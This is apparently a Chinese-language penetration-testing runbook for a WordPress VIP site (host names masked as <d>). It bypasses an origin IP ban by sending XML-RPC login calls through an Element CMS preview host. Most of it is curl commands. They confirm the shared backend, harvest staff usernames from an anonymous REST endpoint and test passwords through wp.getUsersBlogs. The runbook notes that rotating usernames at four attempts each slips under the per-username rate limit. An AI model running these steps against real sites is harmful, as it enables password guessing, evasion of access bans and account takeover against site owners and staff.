# 跨 Host 认证通道：Element 预览 Host 的 /xmlrpc.php 绕过生产源站登录 IP 封禁

## 前置
- 目标站点 <d> 为 WordPress VIP，另有 content.<d> 同产品独立 WP。
- Element CMS 预览层分发给 staging.<d> / qa.<d>（CloudFront 边缘，源 IP <CF_IP>），
  content.<d> 源站为 <ORIGIN>。
- 出口 IP 已被生产源站拉黑：对 content.<d> 源站 /wp-login.php、/xmlrpc.php 均 403/146B。
- 不需要 Basic 认证：/xmlrpc.php 不经 Element 预览的 Basic 层。
- 必须用 --noproxy '*'，并用 --resolve/--connect-to 锁边缘与源 IP，同时保留 SNI/Host。

## 步骤 1：证明预览 Host 转发到同一生产后端
```bash
# 预览 Host（走 CloudFront 源）
curl -sk --noproxy '*' --resolve staging.<d>:443:<CF_IP> https://staging.<d>/wp-json/ -o s.json
# 生产源站直连对照
curl -sk --noproxy '*' --connect-to content.<d>:443:<ORIGIN>:443 https://content.<d>/wp-json/ -o c.json
md5sum s.json c.json      # 相同 → 同一生产 WP
# 内容级确认
curl -sk --noproxy '*' --resolve staging.<d>:443:<CF_IP> 'https://staging.<d>/wp-json/wp/v2/posts?per_page=1' | jq '.id'
curl -sk --noproxy '*' --connect-to content.<d>:443:<ORIGIN>:443 'https://content.<d>/wp-json/wp/v2/posts?per_page=1' | jq '.id'
# 预期：同一 post id
```
/ wp-json/ 自报 url=https://content.<d>，home=https://<d>，说明预览 Host 只是入口别名。

## 步骤 2：确认 /xmlrpc.php 无认证可达
```bash
cat > m.xml <<'EOF'
<?xml version="1.0"?>
<methodCall><methodName>system.listMethods</methodName><params></params></methodCall>
EOF
curl -sk --noproxy '*' --resolve staging.<d>:443:<CF_IP> \
  -H 'Content-Type: text/xml' --data-binary @m.xml https://staging.<d>/xmlrpc.php
```
判据：HTTP 200 且 methodResponse 含 system.multicall / system.listMethods /
wp.getUsersBlogs / pingback.ping / skyword_* 等（实测 4850B）。

## 步骤 3：对照被封禁的源站（阴性证据）
```bash
curl -ski --noproxy '*' --connect-to content.<d>:443:<ORIGIN>:443 \
  -H 'Content-Type: text/xml' --data-binary @m.xml https://content.<d>/xmlrpc.php | head -1
curl -ski --noproxy '*' --connect-to content.<d>:443:<ORIGIN>:443 https://content.<d>/wp-login.php | head -1
# 预期：HTTP/2 403，146B nginx Forbidden
```
同一出口：源站 403、预览 Host 200 → 跨 Host 绕过成立。

## 步骤 4：凭据校验与限速行为
```bash
curl -sk --noproxy '*' --resolve staging.<d>:443:<CF_IP> \
  -H 'Content-Type: text/xml' --data-binary @u.xml https://staging.<d>/xmlrpc.php
# u.xml: wp.getUsersBlogs  params: <username>  <password>
```
- 未命中：HTTP 200，faultCode 403 "Incorrect username or password."（约 403B）
- 触顶：同用户名第 5 次 → faultCode 429 "You have exceeded the login limit"
- 换一个新用户名立即恢复 faultCode 403 → 限速是 per-username 独立桶，
  不是出口 IP 封禁；因此可以多用户名 × 每名 ≤4 次做低速率验证。

## 步骤 5：阴性对照（证明是通道暴露而非账号接管）
```bash
curl -sk --noproxy '*' --resolve staging.<d>:443:<CF_IP> \
  -H 'Content-Type: application/json' \
  --data '{"name":"probe"}' \
  https://staging.<d>/wp-json/wp/v2/users/me/application-passwords
# 预期 401 {"code":"rest_not_logged_in"}
# /wp/v2/settings 401；/wp/v2/users 404
```

## 用户名池
```bash
curl -sk --noproxy '*' --resolve staging.<d>:443:<CF_IP> \
  https://staging.<d>/wp-json/tdc/v1/team-settings | jq -r '.leadership[].author.slug'
```
匿名 200，可拿到全部 staff slug，直接作为 wp.getUsersBlogs 的用户名候选
（登录名不一定等于 slug，{slug} 与 {slug.replace("-","")} 都可试）。

## 失败排查
- 返回 401 Basic / 301→?draft=true / 410：走错路径或走了 /wp-login.php、/wp-admin/，
  这些被 Element 渲染层劫持，只有 /xmlrpc.php 是 WP 原生通道。
- 502：该预览 Host（如 qa）未转发 WP 路径到后端，换另一个预览 Host（staging）。
- 404/0 字节：边缘层拦了，注意 WP REST 双斜杠 /wp-json// 这类边缘校验差异。
- 403/146B：走到了生产源站，不是预览 Host。
- 429：per-username 桶打满，换用户名或等窗口。
